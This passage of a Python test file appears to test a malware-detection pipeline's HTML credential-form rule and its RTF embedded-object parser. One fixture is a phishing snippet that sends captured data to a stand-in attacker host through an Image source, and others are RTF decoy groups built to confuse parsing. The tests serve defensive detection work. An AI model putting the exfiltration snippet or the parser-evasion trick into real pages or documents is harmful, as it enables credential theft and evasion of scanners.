    assert "HTML_CREDENTIAL_FORM" in {i.rule_id for i in pipe.analyze(ctx_id)}

    # 8. Anti-FP: checkbox with id="show-password" or localhost-only exfil must stay clean
    benign_cb = (
        b'<html><body><form action="https://example.org/prefs">'
        b'<input type="checkbox" id="show-password"></form></body></html>'
    )
    ctx_cb = AnalysisContext(path=Path("cb.html"), data=benign_cb, size=len(benign_cb), detected_type="html")
    assert "HTML_CREDENTIAL_FORM" not in {i.rule_id for i in pipe.analyze(ctx_cb)}

    # 7b. new Image without parens + multi-token autocomplete + localhost:port@evil exfil
    phish_noparen = (
        b'<html><body><input type="text" autocomplete="section-login current-password">'
        b'<script>var i = new Image; i.src = "https://localhost:80@evil.invalid/steal";</script>'
        b"</body></html>"
    )
    ctx_np = AnalysisContext(
        path=Path("np.html"), data=phish_noparen, size=len(phish_noparen), detected_type="html"
    )
    assert "HTML_CREDENTIAL_FORM" in {i.rule_id for i in pipe.analyze(ctx_np)}

    benign_loc_pw = (
        b'<html><body><input name="passwd">'
        b'<script>var img = new Image(); img.src = "http://localhost/pixel.gif";</script>'
        b"</body></html>"
    )
    ctx_lpw = AnalysisContext(
        path=Path("lpw.html"), data=benign_loc_pw, size=len(benign_loc_pw), detected_type="html"
    )
    assert "HTML_CREDENTIAL_FORM" not in {i.rule_id for i in pipe.analyze(ctx_lpw)}

    # Anti-FP: .action == comparison must not fire HTML_CREDENTIAL_FORM
    benign_act_cmp = (
        b'<html><body><form><input name="passwd"></form>'
        b'<script>if (document.forms[0].action == "https://example.org/help") { console.log("ok"); }</script>'
        b"</body></html>"
    )
    ctx_ac = AnalysisContext(
        path=Path("ac.html"), data=benign_act_cmp, size=len(benign_act_cmp), detected_type="html"
    )
    assert "HTML_CREDENTIAL_FORM" not in {i.rule_id for i in pipe.analyze(ctx_ac)}


def test_rtf_ignorable_group_with_nested_objdata_does_not_abort_stream():
    r"""F-06: {\*\junk \objdata 00} inside a real \objdata stream is ignored, preserving payload."""
    ole_payload = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64
    hex_ole = ole_payload.hex().encode("ascii")
    for decoy in (
        b"{\\*\\junk \\objdata 00}",
        b"{\\*\\objdata 00}",
        b"{\r\n\\*\\junk \\objdata 00}",
    ):
        rtf = b"{\\rtf1{\\objdata " + hex_ole[:16] + decoy + hex_ole[16:] + b"}}"
        objs = list(iter_rtf_objects(rtf))
        assert len(objs) == 1, decoy
        assert objs[0][1] == ole_payload, decoy
